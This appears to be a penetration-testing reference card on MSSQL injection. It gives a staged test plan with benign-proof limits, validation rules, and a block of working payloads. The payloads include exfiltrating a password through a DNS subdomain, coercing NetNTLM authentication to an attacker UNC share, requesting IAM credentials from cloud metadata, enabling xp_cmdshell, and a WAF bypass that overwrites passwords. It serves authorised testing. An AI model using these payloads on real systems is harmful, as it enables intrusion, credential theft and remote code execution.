# MSSQL Injection: AD Enumeration, SSRF/OOB, File Read, RCE, WAF Bypass

`pentesting-web/sql-injection/mssql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mssql-injection.md)

> MSSQL injection enables domain user enumeration via SID walking, OOB/SSRF and NetNTLM coercion through file/audit stored functions and UNC paths, local file read, CLR-UDF HTTP SSRF, and xp_cmdshell RCE, with MSSQL-specific WAF bypasses.

## Fire when you see (fingerprints)
- MSSQL backend (SQL Server), error text referencing @@version, information_schema, T-SQL constructs
- SQL injection sink against MSSQL; stacked-query support
- Permissions discoverable via fn_my_permissions(NULL,'SERVER'/'DATABASE')


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm MSSQL — error text referencing T-SQL/`@@version`/`information_schema`, `FOR JSON AUTO`/`concat_ws` supported, stacked queries execute without `;` (`SELECT 'a' SELECT 'b'`) · *expect:* a SQL-Server-specific tell · *→* pass: P1 · fail: **backend not confirmed MSSQL (DB uncharacterized in fingerprint; a PHP estate is likelier MySQL/MariaDB) — stop** unless an MSSQL-backed vendor/staff host surfaces.
- [P0.2] owned-account context if the sink is authed; proxy on; operator fires; baseline the injectable request. **Permission-first discipline:** run `fn_my_permissions`/`IS_SRVROLEMEMBER` **before** each privileged primitive so nothing fires blind. Manual low-volume only (no mass extraction). (Staging `display_errors=On` leaks paths but is a separate DB — not prod.)

**P1 · Surface mapping**
- [P1.1] Classify the sink: in-band/error-visible vs blind/OOB-only; stacked-query support; is it behind the CF / AWS WAF (→ the WAF-bypass set is required)?
- [P1.2] Enumerate current permissions (gates every rung): `SELECT * FROM fn_my_permissions(NULL,'SERVER')` for `VIEW SERVER STATE|VIEW SERVER PERFORMANCE STATE|CONTROL SERVER|VIEW SERVER SECURITY AUDIT|ADMINISTER BULK OPERATIONS`; `IS_SRVROLEMEMBER('sysadmin'|'bulkadmin')` (card Detection; note 2022+ shifted several funcs to PERFORMANCE STATE / SECURITY AUDIT).

**P2 · Detection probes**
- [P2.1] Error-based confirm (WAF-safe) — *do:* concat with `%2b` into a type-conversion function: `…%2buser_name(@@version)` / `DB_NAME()` / `FILE_NAME()` (card Bypasses) · *expect:* a conversion error leaking the function's string result (version in the error) · *→* pass: P3 · fail: P2.2.
- [P2.2] WAF-evasion (if AND/OR/UNION filtered by CF/AWS WAF) — *do:* non-standard whitespace `%C2%85`/`%C2%A0`, `0e`/`0x` prefix before UNION, period-for-space `from.users`, unorthodox stacked `SELECT 'a' SELECT 'b'` (card Bypasses/Payloads) · *expect:* a variant lands where the plain keyword was blocked (403→normal) · *→* pass: P3 · fail: P2.3.
- [P2.3] Blind/OOB reachability — *do:* if no in-band output, trigger a DNS-only callback (permission-gated per P1.2) via a file/audit function or `xp_dirtree` to a **unique** OOB subdomain label · *expect:* DNS/SMB hit at your Collaborator carrying the token · *→* pass: P3 · fail: no OOB egress.

**P3 · Confirmation**
- [P3.1] Deterministic single-variable confirm — baseline `id` vs `id`+`%2b`-error-vector returning a known scalar (`@@version` or `1%2b1`) in the error/JSON (FOR JSON needs an alias for scalars); *expect:* the injected scalar appears, baseline does not — one variable changed.

**P4 · Exploitation ladder** (each rung permission-checked first; stop at the benign proof)
- [P4.1] Read primitive — recover ONE non-sensitive scalar (`@@version`, `DB_NAME()`, your own row), optionally shaped with `FOR JSON AUTO` but on a single value · *expect:* the value returns ⇒ read primitive. **Floor:** FOR JSON mass-table extraction = exfiltration — prove on one benign cell and **stop**.
- [P4.2] Local file read — `SELECT * FROM OPENROWSET(BULK N'C:/Windows/win.ini',SINGLE_CLOB) AS x` (needs ADMINISTER BULK OPERATIONS; runs as the SQL service account) · *expect:* a **benign** OS file's content returns ⇒ file-read primitive. **Floor:** read a non-sensitive marker file only; no secrets/creds beyond an existence proof.
- [P4.3] NetNTLM coercion (OOB) — `EXEC master..xp_dirtree '\\<oob>\x'` / `fn_xe_file_target_read_file(...,'\\'%2b<benign-token>%2b'.<oast>\1.xem',…)` / `sys.dm_os_enumerate_filesystem('\\<oob>\share','*')` (card Payloads) · *expect:* inbound SMB auth carrying the SQL service-account NetNTLM at your listener. **Floor:** existence proof only — no relay, no crack (lateral movement forbidden); OOB labels carry a non-sensitive token, never real secret bytes. (Classic `\\attacker` UNC is on-prem only; Azure SQL reads `https://` blob — card Notes.)

**P5 · Escalation & chaining**
- [P5.1] SSRF → cloud metadata — CLR `dbo.http(@url)` or an OOB fetch to `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (card Payloads) · *expect:* the metadata endpoint is **reachable** · pivot → ssrf.md. **Floor:** confirm *reachability* with a benign request and stop — do **not** pull/exfil live IAM creds.
- [P5.2] Stacked-query → `xp_cmdshell` RCE — enable via `sp_configure` **only if sysadmin** (P1.2), run a benign marker `whoami`/`hostname`/`id` (card Payloads) · *expect:* benign command output ⇒ RCE at the demonstrated ceiling · pivot → pentesting-mssql / command-injection. **Floor:** benign markers only (scope-mandated), no further commands, no persistence.
- [P5.3] CLR assembly load (sa/dbo) → arbitrary .NET HTTP — **reference-only** ceiling (card Exploitation); same benign-marker bound, stage only on operator approval.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture per rung: baseline req/resp, the injected req/resp, the single changed variable, before/after, the OOB listener capture (P2.3/P4.3), the benign command output (P5.2), raw HTTP + screenshot/HAR + video PoC. Run the 8-gate (Reproducible · Deterministic · In-scope · Security-relevant · Evidenced · Non-speculative · Honestly-assessed). Severity = demonstrated ceiling: error-based read = medium/high; file-read / NetNTLM-coercion = high; proven `xp_cmdshell` or SSRF-to-metadata-reachable = critical — scored only at what you *demonstrated* benignly, not imagined. Confound check: WAF 403 vs app error; permission-denied vs not-vulnerable.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence path to this card's `## Live results` (+ `status`) and engagement memory; log the permission set observed (it bounds every rung) and which WAF-bypass variant landed. Refutations first-class (e.g. OOB egress blocked, bulkadmin absent).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a deterministic single-variable confirm, repeated vs baseline — a timing delta (`WAITFOR DELAY '0:0:5'` vs `'0:0:0'`), OR a type-conversion error leaking a planted scalar (`…%2buser_name(@@version)` → the version string inside the error), the injected scalar present and the baseline's absent; for blind/SSRF/NetNTLM rungs, a unique-token DNS/SMB callback from the target egress. Never the real table — prove on a known scalar / planted sentinel.
- **Success shapes:** MSSQL fingerprint — `Incorrect syntax near` / conversion error, `FOR JSON AUTO` (scalars need an alias), stacked without `;` (`SELECT 'a' SELECT 'b'`); error-based type-conversion funcs `SUSER_NAME()`/`USER_NAME()`/`DB_NAME()`/`FILE_NAME()`/`TYPE_NAME()`/`COL_NAME()`; WAF-evasion variants that still land (`%C2%85`/`%C2%A0` whitespace, `0e`/`0x`-prefixed UNION, `from.users`, `\N` separator) — a variant firing where the plain keyword 403'd is a positive; NetNTLM/OOB on SMB 445 via `xp_dirtree`/`fn_xe_file_target_read_file`/`fn_get_audit_file`/`fn_trace_gettable`/`sys.dm_os_enumerate_filesystem`/`OPENROWSET(BULK)`/`BULK INSERT` → inbound SMB auth carrying the SQL service-account NetNTLM (permission-gated: VIEW SERVER STATE / VIEW SERVER PERFORMANCE STATE on 2022+ / CONTROL SERVER / VIEW SERVER SECURITY AUDIT / ADMINISTER BULK OPERATIONS; Azure SQL reads `https://` blob, not UNC); file-read — a benign OS file (`C:/Windows/win.ini`) via `OPENROWSET(BULK...,SINGLE_CLOB)`; SSRF — `169.254.169.254` reachable via CLR `dbo.http`; `xp_cmdshell` RCE — benign Windows marker (`whoami`→`NT AUTHORITY\…`, `hostname`, `systeminfo`) after `sp_configure` enable, sysadmin only. Reject a WAF 403 (not an app error) and permission-denied (blocked-by-control, not "not vulnerable").
- **Benign proof (floor):** one scalar/sentinel via the timing/error oracle then STOP (`FOR JSON` mass-table = exfiltration, forbidden); one benign file (`win.ini`) for file-read; NetNTLM = capture one challenge, no relay/crack; SSRF = confirm reachability with a benign request, do NOT pull live IAM creds; `xp_cmdshell` = one read-only marker, no persistence; CLR assembly load = reference-only, operator-fires.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: boolean/timing confirmed, no data path = Medium; error-based read with a proven path = High; file-read / NetNTLM-coercion = High; proven `xp_cmdshell` command output, or SSRF reaching cloud metadata with a privileged response = Critical; scored only at the benignly demonstrated rung.
- **Fallback:** clean deterministic oracle (timing / error-scalar / OOB token / per-OS command marker).

**Dedup:** per-input · key = {injectable param × route-template} — each injection sink is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Fingerprint via @@version, FOR JSON AUTO support, concat_ws
- Check permissions before each primitive: SELECT * FROM fn_my_permissions(NULL,'SERVER') WHERE permission_name IN ('VIEW SERVER STATE','VIEW SERVER PERFORMANCE STATE','CONTROL SERVER','VIEW SERVER SECURITY AUDIT','ADMINISTER BULK OPERATIONS'); IS_SRVROLEMEMBER('bulkadmin'); EXEC sp_helprotect '<func>'
- Error-based confirmation via type-conversion functions (USER_NAME, DB_NAME etc.)


## Exploitation
- AD enumeration: SELECT DEFAULT_DOMAIN(); fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator')) to get domain SID (last 4 bytes = RID 500 big-endian); SUSER_SNAME(SID) to resolve usernames, brute-force RIDs 1000-2000
- OOB/SSRF + NetNTLM coercion via UNC path in fn_xe_file_target_read_file / fn_get_audit_file / fn_trace_gettable (exfil via subdomain label)
- xp_dirtree / xp_fileexist / xp_subdirs make SMB requests (TCP 445 only) to attacker share -> NetNTLM capture
- sys.dm_os_enumerate_filesystem / sys.dm_os_file_exists coerce SMB auth when xp_dirtree revoked
- OPENROWSET(BULK...) / BULK INSERT read local files and touch attacker UNC paths, leaking service-account NetNTLM
- CLR UDF (SQLHttp) via sp_add_trusted_assembly + CREATE ASSEMBLY -> dbo.http(url) WebClient GET for SSRF to 169.254.169.254
- xp_cmdshell for OS command execution/SSRF
- Mass table extraction in one query via FOR JSON AUTO; retrieve running queries via sys.dm_exec_requests + sys.dm_exec_sql_text (needs VIEW SERVER STATE)


## Escalation
- SQLi -> SSRF to cloud metadata (169.254.169.254/latest/meta-data/iam/security-credentials/...) -> IAM creds
- File/UNC functions -> NetNTLM of SQL Server service account -> relay/crack -> lateral movement
- Stacked queries -> enable xp_cmdshell (sp_configure) -> RCE
- sa/dbo access -> CLR assembly load -> arbitrary .NET HTTP/code execution


## Bypasses
- Error-based vectors to evade AND/OR WAF rules: concat with %2b and type-conversion functions (SUSER_NAME(), USER_NAME(), PERMISSIONS(), DB_NAME(), FILE_NAME(), TYPE_NAME(), COL_NAME())
- Non-standard whitespace %C2%85 / %C2%A0 between keywords
- Scientific 0e / hex 0x notation prefixing UNION (0eunion+select, 0xunion+select)
- Period instead of space: from.users; \N separator: select\Nnull
- Stacked queries without ';' (MSSQL design): SELECT 'a' SELECT 'b'; collapse multi-statements removing whitespace with /**/ comments
- AWS WAF bypass via unorthodox stacked queries + trailing exec('select 1') to confuse WAF (e.g. admin'exec('update[users]set[password]=''a''')--)


## Payloads
```
master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator'))
1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.<oast>\1.xem',null,null))
SELECT * FROM OPENROWSET(BULK N'C:/Windows/win.ini', SINGLE_CLOB) AS x
EXEC ('master..xp_dirtree "\\'+@user+'.attacker-server\\aa"')
SELECT * FROM sys.dm_os_enumerate_filesystem('\\attacker\share','*')
SET @url='http://169.254.169.254/latest/meta-data/iam/security-credentials/s3fullaccess/'; SELECT dbo.http(@url)
id=-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto--
id=1%C2%85union%C2%85select%C2%A0null,@@version,null--
admin'exec('sp_configure''show advanced options'',''1''reconfigure')exec('sp_configure''xp_cmdshell'',''1''reconfigure')--
```


## Tools
- SQLHttp (infiniteloopltd) CLR UDF project
- PowerUpSQL (UNC path injection cheat sheet)
- Burp Collaborator / OOB listener


## Notes
- Permission requirements shifted on SQL Server 2022+: VIEW SERVER PERFORMANCE STATE for fn_xe_file_target_read_file, VIEW SERVER SECURITY AUDIT for fn_get_audit_file
- Azure SQL DB/MI read https:// blob URLs not UNC, so classic \\attacker OOB mainly works against on-prem SQL Server
- BACKUP/RESTORE TO DISK UNC trick killed by MS16-136 (treat as SQL Server 2008-era only)
- OPENROWSET remote file access runs as SQL Server service account under SQL auth


## Related
- network-services-pentesting/pentesting-mssql-microsoft-sql-server/
- Advanced MSSQL Injection Tricks (PT Swarm)
- oracle-injection.md
